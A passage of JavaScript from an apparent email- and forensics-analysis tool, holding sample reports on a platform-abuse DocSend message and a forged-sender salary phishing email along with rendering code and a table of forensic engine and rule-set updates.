"eml", "Bytes": 30896, "SHA256": "a49236b21ed27374626a1eac337b456d456f834abd45860b79c909ddfed8a796"}, "Message": {"Subject": "Jordan Rivera shared \",\" with you", "From": "DocSend <no-reply@docsend.com>", "FromName": "DocSend", "FromAddress": "no-reply@docsend.com", "FromDomain": "docsend.com", "To": "pat@northwind-shelters.com", "Date": "Wed, 04 Nov 2026 17:03:17 +0000"}, "Verdict": {"Level": "warn", "Label": "REAL SERVICE, UNTRUSTED MESSAGE", "Head": "DocSend really sent this, but someone else wrote it.", "Text": "Anyone can make a free account and have the real service email you. Sender checks pass because the service is genuine, so judge who is behind it and where it leads instead."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "ok", "title": "Sending server allowed (SPF)", "why": "pm-bounces.docsend.com lists 104.245.209.216 as allowed to send its mail."}, {"status": "ok", "title": "Signed by docsend.com (DKIM)", "why": "The signature matches and the message was not changed after it was sent."}, {"status": "ok", "title": "Domain policy check (DMARC)", "why": "From, signature and sending domain line up with docsend.com."}, {"status": "warn", "title": "Replies go to a different domain", "why": "Reply-To is jdr@partner-eng.example – not docsend.com."}, {"status": "warn", "title": "First contact", "why": "Microsoft added \"You don't often get email from …\": nobody in this mailbox has written to this sender before."}]}, {"id": "platform", "title": "WHO IS REALLY BEHIND IT", "rows": [{"status": "info", "title": "Real DocSend message", "why": "Sent by DocSend itself. That proves the service, not the person behind it – anyone can make a free account."}, {"status": "warn", "title": "The shared file has no name", "why": "The subject reads: Jordan Rivera shared \",\" with you. Real shares carry a document title."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "ok", "title": "6 other links look normal", "why": "Go to aka.ms, track.pstmrk.it, assets.docsend.com, ea.pstmrk.it."}, {"status": "ok", "title": "No attachments", "why": "Nothing to open or scan."}]}, {"id": "online", "title": "ONLINE CHECKS", "online": true, "rows": [{"status": "wait", "title": "Sending server owner and blocklists", "why": "Public blocklists and the registry record for 104.245.209.216."}, {"status": "wait", "title": "Today's mail records for docsend.com", "why": "Shows whether the DMARC policy is none, quarantine or reject."}, {"status": "wait", "title": "Age and reputation of the linked domains", "why": "docsend.com, pstmrk.it"}]}], "Meta": [["Subject", "Jordan Rivera shared \",\" with you"], ["From", "DocSend <no-reply@docsend.com>"], ["To", "pat@northwind-shelters.com"], ["Reply-To", "jdr@partner-eng.example"], ["Return-Path", "pm-bounces.docsend.com"], ["Sent", "Wed, 04 Nov 2026 17:03:17 +0000"], ["Message-ID", "<7807acb9-c41e-4190-bd2e-375f078065f8@docsend.com>"]], "Origin": [["First server", "104.245.209.216"], ["Its name", "mta216a-ord.mtasv.net"], ["Name in DNS", "mta216a-ord.mtasv.net"], ["Country", "US (Microsoft's lookup)"], ["Kind", "Mail service: Postmark"]], "OriginIp": "104.245.209.216", "Path": ["ip-172-26-33-238.us-east-2.compute.internal → production-pmta-useast2.internal.postmarkapp.com", "mta216a-ord.mtasv.net [104.245.209.216] → BN2PEPF000044A5.mail.protection.outlook.com", "BN2PEPF000044A5.namprd04.prod.outlook.com [2603:10b6:208:238:cafe::a4] → MN2PR22CA0025.outlook.office365.com", "MN2PR22CA0025.namprd22.prod.outlook.com [2603:10b6:208:238::30] → LV8P220MB1218.NAMP220.PROD.OUTLOOK.COM", "LV8P220MB1218.NAMP220.PROD.OUTLOOK.COM [2603:10b6:408:1bf::5] → PH7P220MB1422.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Ask the recipient whether they know the person behind it, using a number you already have. Don't reply to the email.", "Auth": {"spf": "pass", "dkim": "pass", "dmarc": "pass", "compauth": "pass", "reason": "100", "mailfrom": "pm-bounces.docsend.com", "dkim_d": "docsend.com"}, "LinkDomains": ["docsend.com", "pstmrk.it"], "Online": null}, "on": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:15+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "SAMPLE – Jordan_Rivera_shared_____with_you.eml", "Kind": "eml", "Bytes": 30896, "SHA256": "a49236b21ed27374626a1eac337b456d456f834abd45860b79c909ddfed8a796"}, "Message": {"Subject": "Jordan Rivera shared \",\" with you", "From": "DocSend <no-reply@docsend.com>", "FromName": "DocSend", "FromAddress": "no-reply@docsend.com", "FromDomain": "docsend.com", "To": "pat@northwind-shelters.com", "Date": "Wed, 04 Nov 2026 17:03:17 +0000"}, "Verdict": {"Level": "warn", "Label": "REAL SERVICE, UNTRUSTED MESSAGE", "Head": "DocSend really sent this, but someone else wrote it.", "Text": "Anyone can make a free account and have the real service email you. Sender checks pass because the service is genuine, so judge who is behind it and where it leads instead."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "ok", "title": "Sending server allowed (SPF)", "why": "pm-bounces.docsend.com lists 104.245.209.216 as allowed to send its mail."}, {"status": "ok", "title": "Signed by docsend.com (DKIM)", "why": "The signature matches and the message was not changed after it was sent."}, {"status": "ok", "title": "Domain policy check (DMARC)", "why": "From, signature and sending domain line up with docsend.com."}, {"status": "warn", "title": "Replies go to a different domain", "why": "Reply-To is jdr@partner-eng.example – not docsend.com."}, {"status": "warn", "title": "First contact", "why": "Microsoft added \"You don't often get email from …\": nobody in this mailbox has written to this sender before."}]}, {"id": "platform", "title": "WHO IS REALLY BEHIND IT", "rows": [{"status": "info", "title": "Real DocSend message", "why": "Sent by DocSend itself. That proves the service, not the person behind it – anyone can make a free account."}, {"status": "warn", "title": "The shared file has no name", "why": "The subject reads: Jordan Rivera shared \",\" with you. Real shares carry a document title."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "ok", "title": "6 other links look normal", "why": "Go to aka.ms, track.pstmrk.it, assets.docsend.com, ea.pstmrk.it."}, {"status": "ok", "title": "No attachments", "why": "Nothing to open or scan."}]}, {"id": "online", "title": "ONLINE CHECKS · LOOKED UP 27 NOV 11:54", "online": true, "rows": [{"status": "ok", "title": "Sending server not blocklisted", "why": "Not listed on the 12 blocklists that answered. Owner: Postmark (ActiveCampaign).", "when": "ONLINE 11:54"}, {"status": "ok", "title": "DMARC policy for docsend.com is reject", "why": "Look-alike mail from this exact domain is refused.", "when": "ONLINE 11:54"}, {"status": "ok", "title": "SPF record for docsend.com", "why": "v=spf1 include:_spf.google.com include:mail.zendesk.com include:sendgrid.net include:6191183.spf06.hubspotemail.net include:spf-001ed902.pphosted.com include:mktomail.com ~all", "when": "ONLINE 11:54"}, {"status": "ok", "title": "docsend.com registered 2012-07-18", "why": "14 years old.", "when": "ONLINE 11:54"}]}], "Meta": [["Subject", "Jordan Rivera shared \",\" with you"], ["From", "DocSend <no-reply@docsend.com>"], ["To", "pat@northwind-shelters.com"], ["Reply-To", "jdr@partner-eng.example"], ["Return-Path", "pm-bounces.docsend.com"], ["Sent", "Wed, 04 Nov 2026 17:03:17 +0000"], ["Message-ID", "<7807acb9-c41e-4190-bd2e-375f078065f8@docsend.com>"]], "Origin": [["First server", "104.245.209.216"], ["Its name", "mta216a-ord.mtasv.net"], ["Name in DNS", "mta216a-ord.mtasv.net"], ["Country", "US (Microsoft's lookup)"], ["Kind", "Mail service: Postmark"]], "OriginIp": "104.245.209.216", "Path": ["ip-172-26-33-238.us-east-2.compute.internal → production-pmta-useast2.internal.postmarkapp.com", "mta216a-ord.mtasv.net [104.245.209.216] → BN2PEPF000044A5.mail.protection.outlook.com", "BN2PEPF000044A5.namprd04.prod.outlook.com [2603:10b6:208:238:cafe::a4] → MN2PR22CA0025.outlook.office365.com", "MN2PR22CA0025.namprd22.prod.outlook.com [2603:10b6:208:238::30] → LV8P220MB1218.NAMP220.PROD.OUTLOOK.COM", "LV8P220MB1218.NAMP220.PROD.OUTLOOK.COM [2603:10b6:408:1bf::5] → PH7P220MB1422.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Ask the recipient whether they know the person behind it, using a number you already have. Don't reply to the email.", "Auth": {"spf": "pass", "dkim": "pass", "dmarc": "pass", "compauth": "pass", "reason": "100", "mailfrom": "pm-bounces.docsend.com", "dkim_d": "docsend.com"}, "LinkDomains": ["docsend.com", "pstmrk.it"], "Online": {"When": "2026-11-27T16:54:15+00:00", "Computer": "WORKSTATION-01", "Errors": ["registry for pstmrk.it: HTTP Error 404: Not Found"], "Keys": []}}}, "pasted": {"off": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:38+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "pasted-headers.txt", "Kind": "headers", "Bytes": 7320, "SHA256": "185fbe1f8a5676272ca9bb0f810dc36a24ca06f786dd1586c75725f69576e5ea"}, "Message": {"Subject": "2026 Base Salary Adjustment ñ Annual Compensation Update", "From": "AdobeSign via Northwind <sam@northwind-shelters.com>", "FromName": "AdobeSign via Northwind", "FromAddress": "sam@northwind-shelters.com", "FromDomain": "northwind-shelters.com", "To": "sam@northwind-shelters.com", "Date": "Thu, 26 Nov 2026 21:15:37 +0000"}, "Verdict": {"Level": "bad", "Label": "FORGED SENDER – DO NOT TRUST", "Head": "This email did not come from northwind-shelters.com.", "Text": "The sender checks fail: 192-210-194-21-host.colocrossing.com is not allowed to send for northwind-shelters.com."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "bad", "title": "Sending server not allowed (SPF)", "why": "northwind-shelters.com does not list 192.210.194.21 as a server that may send its mail."}, {"status": "bad", "title": "No digital signature (DKIM)", "why": "The message is not signed, so nothing proves it came from northwind-shelters.com."}, {"status": "bad", "title": "Domain policy check (DMARC)", "why": "Fails: neither SPF nor DKIM line up with the From address sam@northwind-shelters.com."}, {"status": "warn", "title": "Microsoft delivered it anyway", "why": "Microsoft's overall result says \"pass\" (compauth reason 702) even though the checks failed. That is why it reached the inbox. Set the domain's DMARC policy to reject."}, {"status": "warn", "title": "Sent to itself", "why": "From and To are both sam@northwind-shelters.com. Spoofers do this to hide the real recipient list."}, {"status": "warn", "title": "Name borrows a brand", "why": "Display name is \"AdobeSign via Northwind\", but the address is sam@northwind-shelters.com – not AdobeSign."}, {"status": "warn", "title": "Started on a rented server", "why": "192-210-194-21-host.colocrossing.com (ColoCrossing), not a mail service."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "wait", "title": "Links and attachments", "why": "Only headers were pasted. Check the whole .eml or .msg file to unwrap links and look at attachments."}]}, {"id": "online", "title": "ONLINE CHECKS", "online": true, "rows": [{"status": "wait", "title": "Sending server owner and blocklists", "why": "Public blocklists and the registry record for 192.210.194.21."}, {"status": "wait", "title": "Today's mail records for northwind-shelters.com", "why": "Shows whether the DMARC policy is none, quarantine or reject."}]}], "Meta": [["Subject", "2026 Base Salary Adjustment ñ Annual Compensation Update"], ["From", "AdobeSign via Northwind <sam@northwind-shelters.com>"], ["To", "sam@northwind-shelters.com"], ["Return-Path", "northwind-shelters.com"], ["Sent", "Thu, 26 Nov 2026 21:15:37 +0000"], ["Message-ID", "<aa306125-68ae-44a6-b3a8-fa698903005d@MWH0EPF000C6187.namprd02.prod.outlook.com>"]], "Origin": [["First server", "192.210.194.21"], ["Its name", "[192.210.194.21]"], ["Name in DNS", "192-210-194-21-host.colocrossing.com"], ["Country", "US (Microsoft's lookup)"], ["Kind", "Rented hosting server (ColoCrossing) – not a mail service"]], "OriginIp": "192.210.194.21", "Path": ["192.210.194.21 → MWH0EPF000C6187.mail.protection.outlook.com", "MWH0EPF000C6187.namprd02.prod.outlook.com [2603:10b6:a03:33a:cafe::92] → SJ0PR03CA0026.outlook.office365.com", "SJ0PR03CA0026.namprd03.prod.outlook.com [2603:10b6:a03:33a::31] → PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM", "PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM [2603:10b6:510:318::10] → LV8P220MB1507.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Set the DMARC policy for northwind-shelters.com to quarantine, then reject, so mail like this is refused.", "Auth": {"spf": "fail", "dkim": "none", "dmarc": "fail", "compauth": "pass", "reason": "702", "mailfrom": "northwind-shelters.com", "dkim_d": ""}, "LinkDomains": [], "Online": null}, "on": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:38+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "pasted-headers.txt", "Kind": "headers", "Bytes": 7320, "SHA256": "185fbe1f8a5676272ca9bb0f810dc36a24ca06f786dd1586c75725f69576e5ea"}, "Message": {"Subject": "2026 Base Salary Adjustment ñ Annual Compensation Update", "From": "AdobeSign via Northwind <sam@northwind-shelters.com>", "FromName": "AdobeSign via Northwind", "FromAddress": "sam@northwind-shelters.com", "FromDomain": "northwind-shelters.com", "To": "sam@northwind-shelters.com", "Date": "Thu, 26 Nov 2026 21:15:37 +0000"}, "Verdict": {"Level": "bad", "Label": "FORGED SENDER – DO NOT TRUST", "Head": "This email did not come from northwind-shelters.com.", "Text": "The sender checks fail: 192-210-194-21-host.colocrossing.com is not allowed to send for northwind-shelters.com."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "bad", "title": "Sending server not allowed (SPF)", "why": "northwind-shelters.com does not list 192.210.194.21 as a server that may send its mail."}, {"status": "bad", "title": "No digital signature (DKIM)", "why": "The message is not signed, so nothing proves it came from northwind-shelters.com."}, {"status": "bad", "title": "Domain policy check (DMARC)", "why": "Fails: neither SPF nor DKIM line up with the From address sam@northwind-shelters.com."}, {"status": "warn", "title": "Microsoft delivered it anyway", "why": "Microsoft's overall result says \"pass\" (compauth reason 702) even though the checks failed. That is why it reached the inbox. Set the domain's DMARC policy to reject."}, {"status": "warn", "title": "Sent to itself", "why": "From and To are both sam@northwind-shelters.com. Spoofers do this to hide the real recipient list."}, {"status": "warn", "title": "Name borrows a brand", "why": "Display name is \"AdobeSign via Northwind\", but the address is sam@northwind-shelters.com – not AdobeSign."}, {"status": "warn", "title": "Started on a rented server", "why": "192-210-194-21-host.colocrossing.com (ColoCrossing), not a mail service."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "wait", "title": "Links and attachments", "why": "Only headers were pasted. Check the whole .eml or .msg file to unwrap links and look at attachments."}]}, {"id": "online", "title": "ONLINE CHECKS · LOOKED UP 27 NOV 11:54", "online": true, "rows": [{"status": "bad", "title": "Sending server is blocklisted", "why": "Listed on Spamhaus ZEN and SpamCop. Owner: NETTECH-COLOCROSSING.", "when": "ONLINE 11:54"}, {"status": "warn", "title": "DMARC policy for northwind-shelters.com is \"none\"", "why": "Mail that fails the checks is still delivered. Change it to quarantine, then reject.", "when": "ONLINE 11:54"}, {"status": "ok", "title": "SPF record for northwind-shelters.com", "why": "v=spf1 include:spf.protection.outlook.com ip4:130.131.20.250 -all", "when": "ONLINE 11:54"}, {"status": "ok", "title": "northwind-shelters.com registered 2018-03-09", "why": "8 years old.", "when": "ONLINE 11:54"}]}], "Meta": [["Subject", "2026 Base Salary Adjustment ñ Annual Compensation Update"], ["From", "AdobeSign via Northwind <sam@northwind-shelters.com>"], ["To", "sam@northwind-shelters.com"], ["Return-Path", "northwind-shelters.com"], ["Sent", "Thu, 26 Nov 2026 21:15:37 +0000"], ["Message-ID", "<aa306125-68ae-44a6-b3a8-fa698903005d@MWH0EPF000C6187.namprd02.prod.outlook.com>"]], "Origin": [["First server", "192.210.194.21"], ["Its name", "[192.210.194.21]"], ["Name in DNS", "192-210-194-21-host.colocrossing.com"], ["Country", "US (Microsoft's lookup)"], ["Kind", "Rented hosting server (ColoCrossing) – not a mail service"]], "OriginIp": "192.210.194.21", "Path": ["192.210.194.21 → MWH0EPF000C6187.mail.protection.outlook.com", "MWH0EPF000C6187.namprd02.prod.outlook.com [2603:10b6:a03:33a:cafe::92] → SJ0PR03CA0026.outlook.office365.com", "SJ0PR03CA0026.namprd03.prod.outlook.com [2603:10b6:a03:33a::31] → PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM", "PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM [2603:10b6:510:318::10] → LV8P220MB1507.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Set the DMARC policy for northwind-shelters.com to quarantine, then reject, so mail like this is refused.", "Auth": {"spf": "fail", "dkim": "none", "dmarc": "fail", "compauth": "pass", "reason": "702", "mailfrom": "northwind-shelters.com", "dkim_d": ""}, "LinkDomains": [], "Online": {"When": "2026-11-27T16:54:38+00:00", "Computer": "WORKSTATION-01", "Errors": [], "Keys": []}}}};
var E_SAMPLE_IDS = ['phish', 'genuine', 'platform'];
var E_PASTE_SAMPLE = "Received: from PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM (2603:10b6:510:318::10)\n by LV8P220MB1507.NAMP220.PROD.OUTLOOK.COM with HTTPS; Thu, 26 Nov 2026\n 21:15:41 +0000\nReceived: from SJ0PR03CA0026.namprd03.prod.outlook.com (2603:10b6:a03:33a::31)\n by PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM (2603:10b6:510:318::10) with\n Microsoft SMTP Server (version=TLS1_2,\n cipher=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384) id 15.21.662.7; Thu, 26 Nov\n 2026 21:15:39 +0000\nReceived: from MWH0EPF000C6187.namprd02.prod.outlook.com\n (2603:10b6:a03:33a:cafe::92) by SJ0PR03CA0026.outlook.office365.com\n (2603:10b6:a03:33a::31) with Microsoft SMTP Server (version=TLS1_3,\n cipher=TLS_AES_256_GCM_SHA384) id 15.21.592.13 via Frontend Transport; Thu,\n 26 Nov 2026 21:15:37 +0000\nAuthentication-Results: mx.microsoft.com 1; spf=fail (sender IP is\n 192.210.194.21) smtp.mailfrom=northwind-shelters.com; dkim=none (message not\n signed) header.d=none;dmarc=fail action=none\n header.from=northwind-shelters.com;compauth=pass reason=702\nReceived: from [192.210.194.21] (192.210.194.21) by\n MWH0EPF000C6187.mail.protection.outlook.com (10.167.249.119) with Microsoft\n SMTP Server id 15.21.688.5 via Frontend Transport; Thu, 26 Nov 2026 21:15:37\n +0000\nSubject: 2026 Base Salary Adjustment \u00f1 Annual Compensation Update\nTo: <sam@northwind-shelters.com>\nFrom: AdobeSign via Northwind <sam@northwind-shelters.com>\nDate: Thu, 26 Nov 2026 21:15:37 +0000\nReturn-Path: sam@northwind-shelters.com\nX-MS-Exchange-Organization-AuthAs: Anonymous\nX-Forefront-Antispam-Report: CIP:192.210.194.21;CTRY:US;LANG:en;SCL:1;SRV:;IPV:NLI;SFV:NSPM;H:[192.210.194.21];PTR:192-210-194-21-host.colocrossing.com;CAT:NONE;SFS:(13230040)(20260210001799006)(704160111799003)(704161311799003)(202602250001799009)(7149299003)(260918215300599003)(260918224100599003)(27102699006)(19002099009)(18002099003)(4076899003)(8096899003)(261120114016399006)(55112099003)(56012099006)(5063699009)(261026140227099003)(261022105027099003)(261028144727099003)(261009223027099003)(261021123027099003)(261021135927099003)(10067099003)(261026121527099003)(3760100006);DIR:INB;";
var E_TAG = { ok: ['PASS', '#1c6b31'], warn: ['CHECK', '#8a5a00'], bad: ['FAIL', '#a11b12'], wait: ['ONLINE', '#8e8e93'], info: ['INFO', '#0858b3'] };
var E_VCOL = { bad: ['#d70015', 'M7 7l10 10M17 7L7 17', '#a11b12'], warn: ['#f0a400', 'M12 7v6M12 16.5v.5', '#8a5a00'], ok: ['#1f9d45', 'M6 12.5l4 4 8-9', '#1c6b31'], info: ['#0a6cdb', 'M12 10v6M12 7v.5', '#0858b3'] };
// Turns one Email check report (the engine's report.json) into what the screen shows. Used by the prototype and the app.
function eView(rep, o) {
  var s = o.s, self = o.self;
  var count = { ok: 0, warn: 0, bad: 0, wait: 0, info: 0 }; var first = '';
  var sections = (rep.Sections || []).map(function (sec, si) {
    return { title: sec.title, rows: (sec.rows || []).map(function (r, ri) {
      var st = E_TAG[r.status] ? r.status : 'info'; count[st]++;
      var key = si + '-' + ri; if (!first && (st === 'bad' || (st === 'warn' && !first))) { first = key; }
      var on = key === (s.eRowSel || '');
      return { key: key, isOk: st === 'ok', isWarn: st === 'warn', isBad: st === 'bad', isWait: st === 'wait', isInfo: st === 'info', title: r.title, why: r.why, when: r.when || '',
        tag: E_TAG[st][0], tagStyle: 'flex: none; font-size: 12px; font-weight: 600; white-space: nowrap; color: ' + E_TAG[st][1] + ';',
        hasChain: !!(r.chain && r.chain.length), chain: (r.chain || []).map(function (h, hi) { return { n: hi + 1, host: h.host, path: h.path, note: h.note }; }),
        isLink: !!r.safe, safe: r.safe || '',
        copySafe: function () { o.copy(r.safe || ''); },
        pick: function () { self.setState({ eRowSel: key }); } };
    }) };
  });
  var selKey = s.eRowSel || first || '0-0'; var det = null;
  sections.forEach(function (sec) { sec.rows.forEach(function (r) { var on = r.key === selKey; if (on) { det = r; } r.sel = on;
    r.rowStyle = 'width: 100%; display: flex; align-items: center; gap: 12px; min-height: 54px; padding: 6px 20px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;'); }); });
  det = det || (sections[0] && sections[0].rows[0]) || { tag: '', tagStyle: '', title: '', why: '', hasChain: false, chain: [], isLink: false, copySafe: function () {} };
  var lv = (rep.Verdict && rep.Verdict.Level) || 'info'; var vc = E_VCOL[lv] || E_VCOL.info;
  var onl = rep.Online; var hm = function (t) { var d = new Date(t); return isNaN(d) ? '' : d.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }); };
  var ban = onl ? ['#e3f6e8', '#1c6b31', 'M6 12.5l4 4 8-9', 'Offline checks ' + hm(rep.CheckedOffline) + ' · updated online ' + hm(onl.When) + (onl.Computer ? ' on ' + onl.Computer : '') + (onl.Errors && onl.Errors.length ? ' · ' + onl.Errors.length + ' lookup(s) did not answer' : '')]
    : o.updating ? ['#e8f1fc', '#0a6cdb', 'M5 12.5a10 10 0 0 1 14 0M8.5 16a5 5 0 0 1 7 0', 'Looking up blocklists, mail records and reputation · links are not opened']
    : o.net ? ['#e8f1fc', '#0a6cdb', 'M5 12.5a10 10 0 0 1 14 0M8.5 16a5 5 0 0 1 7 0', 'Offline checks done (definitions ' + (rep.Definitions || '') + ') · internet found, ' + count.wait + ' online checks available']
    : ['#e3e3e8', '#3c3c43', 'M5 12.5a10 10 0 0 1 14 0M8.5 16a5 5 0 0 1 7 0M3 3l18 18', 'Offline checks done (definitions ' + (rep.Definitions || '') + ') · no internet here. Save the report and update it on a connected computer.'];
  var kv = function (a) { return (a || []).map(function (m) { return { k: m[0], v: m[1] }; }); };
  var file = rep.File || {};
  return {
    eSections: sections, eDetTag: det.tag, eDetTagStyle: det.tagStyle, eDetTitle: det.title, eDetWhy: det.why, eDetHasChain: det.hasChain, eDetChain: det.chain, eDetIsLink: det.isLink, eDetCopySafe: det.copySafe, eDetSafe: det.safe || '',
    eNBad: count.bad, eNWarn: count.warn, eNOk: count.ok, eNWait: count.wait,
    eBannerStyle: 'flex: none; display: flex; align-items: center; gap: 10px; min-height: 40px; padding: 4px 20px; box-sizing: border-box; font-size: 13px; line-height: 18px; border-bottom: 1px solid #e5e5ea; background: ' + ban[0] + '; color: ' + ban[1] + ';',
    eBannerIcon: ban[2], eBannerText: ban[3], eCanUpdate: !!o.net && !onl && !o.updating, eUpdating: !!o.updating, eUpdPct: o.updPct || 0,
    eVerdictStyle: 'flex: none; display: flex; align-items: center; gap: 14px; padding: 14px 20px; background: #ffffff; border-bottom: 1px solid #e5e5ea; box-shadow: inset 5px 0 0 ' + vc[0] + ';',
    eVerdictIconBox: 'flex: none; width: 42px; height: 42px; display: flex; align-items: center; justify-content: center; background: ' + vc[0] + '; ' + (lv === 'bad' ? 'clip-path: polygon(30% 0, 70% 0, 100% 30%, 100% 70%, 70% 100%, 30% 100%, 0 70%, 0 30%);' : lv === 'warn' ? 'clip-path: polygon(50% 4%, 100% 96%, 0 96%); padding-top: 8px; box-sizing: border-box;' : 'border-radius: 50%;'),
    eVerdictIcon: vc[1], eVerdictLbl: (rep.Verdict && rep.Verdict.Label) || '', eVerdictLblStyle: 'font-size: 13px; font-weight: 600; letter-spacing: 0.02em; color: ' + vc[2] + ';',
    eHead: (rep.Verdict && rep.Verdict.Head) || '', eText: (rep.Verdict && rep.Verdict.Text) || '',
    eMeta: kv(rep.Meta).concat([{ k: 'File', v: (file.Name || '') + ' · ' + (file.Bytes || 0) + ' bytes · SHA-256 ' + (file.SHA256 || '') }]), eOrigin: kv(rep.Origin), ePath: rep.Path || [], eTodo: rep.Todo || '',
    eSummary: ((rep.Verdict && rep.Verdict.Label) || '') + ' – ' + ((rep.Message && rep.Message.Subject) || '') + ' (' + count.bad + ' failed, ' + count.warn + ' need attention)'
  };
}
function eListRow(subject, from, level, label, cur, open) {
  var col = { bad: '#d70015', warn: '#f0a400', ok: '#1f9d45', info: '#0a6cdb' }[level] || '#c6c6c8';
  return { subject: subject || '(no subject)', from: from, dot: col, state: label || 'Not checked yet', stateColor: { bad: '#a11b12', warn: '#8a5a00', ok: '#1c6b31', info: '#0858b3' }[level] || '#8e8e93', open: open,
    style: 'width: 100%; display: flex; gap: 10px; align-items: flex-start; padding: 12px 16px; border: 0; border-bottom: 1px solid #f0f0f3; text-align: left; ' + (cur ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') };
}
// ----- updates: [id, group, name, installed, latest, source, what, notes[], cases, auto]
var UPD = [
  ['app', 'APP', 'traceCORE', '7.2.2', '7.2.3', 'github.com/jmorgan895/tracecore · Releases', 'The program, its scripts and this interface.', ['Email check with offline and online sender checks', 'Full-window layout with side-by-side panes', 'Updates screen, version freeze per case', 'Fix: stop button on the progress page responds immediately'], '', false],
  ['velo', 'ENGINES', 'Velociraptor', '0.77.3', '0.77.3', 'Velocidex · GitHub release, maker signature checked', 'Collects and reads Windows evidence: event logs, registry, browser and file-system records.', ['No change'], '', false],
  ['ez', 'ENGINES', 'EZ Tools (EvtxECmd, RECmd, MFTECmd…)', '2026.10.30', '2026.11.21', 'Eric Zimmerman · maker signature checked', 'Parses event logs, registry hives and the NTFS file table into timelines.', ['EvtxECmd: faster on large Security logs', 'MFTECmd: reads $LogFile records from newer Windows 11 builds'], 'Used by 1 case: CASE-2026-0001', false],
  ['hind', 'ENGINES', 'Hindsight', '2025.07', '2025.07', 'obsidianforensics · GitHub release', 'Reads Chrome and Edge history, downloads, cookies and sessions.', ['No change'], '', false],
  ['yara', 'ENGINES', 'YARA', '4.5.4', '4.5.4', 'VirusTotal · GitHub release', 'Matches files against malware rules.', ['No change'], '', false],
  ['sys', 'ENGINES', 'Sysinternals tools', '2026.10.08', '2026.11.17', 'Microsoft · download.sysinternals.com, Microsoft signature checked', 'Start-up items, file signatures, connections and more. Not shipped with the public edition; fetched from Microsoft.', ['Autoruns 14.2: new scheduled-task locations', 'Sigcheck 2.92: catalog-signed driver fix'], '', false],
  ['mail', 'DEFINITIONS', 'Mail Intel', '2026.11.27', '2026.11.27', 'Elemental pack (GitHub) + URLhaus, Spamhaus DROP, iptoasn, Tranco', 'What Email check knows offline: phishing links, criminal servers, real mail services, look-alikes and known tricks.', ['+612 phishing links, −1,040 expired', '+2 rules: Google app-password alert abuse, recovery-contact request'], 'Previous 2026.11.25 kept: used by 1 email report', true],
  ['sigma', 'DEFINITIONS', 'Sigma rules (event logs)', 'r2026-11-24', 'r2026-11-24', 'SigmaHQ · Detection Rule License 1.1', 'Community rules that spot attacker activity in Windows event logs.', ['+14 rules, including 3 for remote-support tool installs'], 'Previous r2026-11-10 kept: used by 1 case', true],
  ['maps', 'DEFINITIONS', 'Event log maps', '2026-11-20', '2026-11-20', 'EvtxECmd maps · MIT', 'How each Windows and Microsoft app event ID is laid out, so fields land in the right timeline columns.', ['+6 maps: Windows 11 24H2 sign-in events, Defender ASR'], '', true],
  ['kape', 'DEFINITIONS', 'Artifact locations (KAPE targets)', '2026-11-12', '2026-11-12', 'KapeFiles · MIT', 'Where each app keeps its logs and history, so collections stay current as apps change.', ['No change'], '', true],
  ['rmm', 'DEFINITIONS', 'Remote-access tools (LOLRMM)', '2026-11-25', '2026-11-25', 'lolrmm.io · Apache-2.0', 'Every known remote-support tool with its files, services and network signs – for "did someone remote in?".', ['+3 tools added'], 'Previous 2026-11-02 kept: used by 1 case', true],
  ['yrules', 'DEFINITIONS', 'YARA rules (signature-base)', '2026-11-19', '2026-11-19', 'Neo23x0 · Detection Rule License 1.1', 'Malware and hacking-tool rules for file scans.', ['No change'], '', true],
  ['m365', 'DEFINITIONS', 'Microsoft 365 and Entra log maps', '2026.11', '2026.11', 'Microsoft Learn schemas · Elemental', 'How to read exported Microsoft 365 audit logs and Entra sign-in logs.', ['New sign-in fields: token protection, session ID', 'Audit log: MailItemsAccessed for standard licences'], '', true],
  ['bank', 'DEFINITIONS', 'Bank log import profiles', '3 banks', '3 banks', 'Elemental', 'Column layouts for bank session and ACH exports (Example Bank, PNC, Chase).', ['No change'], '', true]
];
// ----- clients › matters › cases (each piece of data belongs to exactly one place)
var CM_CLIENTS = [
  { id: 'els', name: 'Northwind Shelters', profile: [['Office internet', '203.0.113.30 · Corp Office'], ['Home internet', '198.51.100.28 · Sam (home)'], ['Banks', 'Example Bank'], ['May approve payments', 'Approver A, Approver B'], ['Mail domains', 'northwind-shelters.com, elementalenterprise.com']],
    matters: [
      { id: 'dbach', name: 'Example Bank ACH fraud', period: '2 Nov – 5 Nov 2026', tz: 'Eastern', color: '#0a6cdb',
